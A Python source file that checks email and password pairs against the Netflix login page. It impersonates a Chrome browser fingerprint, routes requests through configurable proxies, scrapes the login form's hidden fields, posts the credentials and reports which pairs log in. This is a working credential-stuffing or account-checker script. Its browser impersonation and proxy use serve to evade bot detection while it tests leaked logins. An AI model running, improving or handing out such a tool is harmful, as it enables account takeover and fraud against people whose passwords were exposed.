import os
import re
from urllib.parse import urlparse
from curl_cffi.requests import AsyncSession

PROXY_SERVER = os.environ.get("PROXY_SERVER", "").replace("[", "").replace("]", "").strip()
PROXY_USERNAME = os.environ.get("PROXY_USERNAME", "").strip()
PROXY_PASSWORD = os.environ.get("PROXY_PASSWORD", "").strip()


def _build_proxy_url() -> str | None:
    if not PROXY_SERVER:
        return None
    raw = PROXY_SERVER

    if "://" not in raw and "@" not in raw:
        parts = raw.split(":")
        if len(parts) == 4:
            host, port, user, pwd = [p.strip() for p in parts]
            return f"http://{user}:{pwd}@{host}:{port}"
        if len(parts) == 2:
            host, port = [p.strip() for p in parts]
            if PROXY_USERNAME and PROXY_PASSWORD:
                return f"http://{PROXY_USERNAME}:{PROXY_PASSWORD}@{host}:{port}"
            return f"http://{host}:{port}"

    candidate = raw if "://" in raw else f"http://{raw}"
    parsed = urlparse(candidate)
    if parsed.hostname and parsed.port:
        user = PROXY_USERNAME or (parsed.username or "")
        pwd = PROXY_PASSWORD or (parsed.password or "")
        scheme = parsed.scheme or "http"
        if user and pwd:
            return f"{scheme}://{user}:{pwd}@{parsed.hostname}:{parsed.port}"
        return f"{scheme}://{parsed.hostname}:{parsed.port}"

    return raw


def _extract_hidden_inputs(html_text: str) -> dict[str, str]:
    fields: dict[str, str] = {}
    for match in re.finditer(r"<input\b[^>]*>", html_text, flags=re.IGNORECASE):
        tag = match.group(0)
        name_m = re.search(r'\bname=["\']([^"\']+)["\']', tag, flags=re.IGNORECASE)
        if not name_m:
            continue
        type_m = re.search(r'\btype=["\']([^"\']+)["\']', tag, flags=re.IGNORECASE)
        input_type = (type_m.group(1).lower() if type_m else "")
        if input_type in ("hidden", ""):
            val_m = re.search(r'\bvalue=["\']([^"\']*)["\']', tag, flags=re.IGNORECASE)
            fields[name_m.group(1)] = val_m.group(1) if val_m else ""
    return fields


async def check_netflix_credentials(email: str, password: str) -> tuple[bool, str]:
    proxy_url = _build_proxy_url()
    proxies = {"http": proxy_url, "https": proxy_url} if proxy_url else None
    print(f"[validator] curl_cffi check for {email} | proxy={'yes' if proxies else 'no'}", flush=True)

    headers = {
        "User-Agent": (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/131.0.0.0 Safari/537.36"
        ),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Upgrade-Insecure-Requests": "1",
    }

    try:
        async with AsyncSession(impersonate="chrome131", timeout=25) as session:
            # Step 1: Load login page to establish session cookies & inspect response
            get_resp = await session.get(
                "https://www.netflix.com/login",
                headers=headers,
                proxies=proxies,
                allow_redirects=True,
            )
            html_body = get_resp.text or ""
            lower_body = " ".join(html_body.lower().split())
            print(
                f"[validator] GET status={get_resp.status_code} url={get_resp.url} len={len(html_body)}",
                flush=True,
            )

            if "something went wrong" in lower_body:
                return False, f"Transient HTTP block/error on {get_resp.url} (status={get_resp.status_code})"

            # Step 2: Build payload from any hidden inputs + email/password
            payload = _extract_hidden_inputs(html_body)
            payload["userLoginId"] = email
            payload["password"] = password

            post_headers = {
                **headers,
                "Content-Type": "application/x-www-form-urlencoded",
                "Origin": "https://www.netflix.com",
                "Referer": str(get_resp.url),
            }

            post_resp = await session.post(
                str(get_resp.url),
                data=payload,
                headers=post_headers,
                proxies=proxies,
                allow_redirects=True,
            )
            post_html = post_resp.text or ""
            post_lower = " ".join(post_html.lower().split())
            post_url = str(post_resp.url).lower()

            print(
                f"[validator] POST status={post_resp.status_code} url={post_url} len={len(post_html)}",
                flush=True,
            )

            invalid_markers = [
                "incorrect password",
                "wrong password",
                "sorry, we can't find an account",
                "can't find an account with this email",
                "no account found with this email",
                "doesn't match our records",
            ]
            if any(m in post_lower for m in invalid_markers):
                return False, f"Invalid credentials ({post_resp.status_code})"

            success_markers = [
                "/browse",
                "/youraccount",
                "/profiles",
                "who's watching?",
                "manage profiles",
                "sign-in code",
                "verification code",
            ]
            if any(m in post_url or m in post_lower for m in success_markers):
                return True, f"Authenticated / code flow ({post_url})"

            return False, f"Unclear HTTP response status={post_resp.status_code} url={post_url}"

    except Exception as exc:
        print(f"[validator] curl_cffi error: {type(exc).__name__}: {exc}", flush=True)
        return False, f"HTTP error: {type(exc).__name__}: {exc}"
